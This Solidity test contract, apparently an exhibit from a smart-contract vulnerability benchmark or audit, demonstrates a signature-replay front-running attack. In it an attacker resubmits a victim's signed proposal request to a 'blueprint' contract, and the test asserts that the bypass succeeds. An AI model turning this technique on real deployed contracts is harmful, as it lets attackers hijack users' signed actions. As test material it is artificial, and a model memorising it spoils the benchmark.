// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_562_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        uint256 pk = 0xA11CE;
        address alice = vm.addr(pk);
        address eve = address(0xB0B);

        _victim(alice);
        _attacker(eve);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory base64RecParam = "base64RecParam";
        string memory serverURL = "serverURL";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, base64RecParam, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSignature(
            "createProjectIDAndProposalRequestWithSig(bytes32,string,string,bytes)",
            pid, base64RecParam, serverURL, sig
        );

        vm.startPrank(eve);
        bool ok = _bypass("signatureReplayCreatesProject", address(blueprint), data);
        vm.stopPrank();
        assertTrue(ok, "bypass failed");

        assertEq(blueprint.getLatestUserProjectID(alice), pid, "project not created for alice");
    }
}
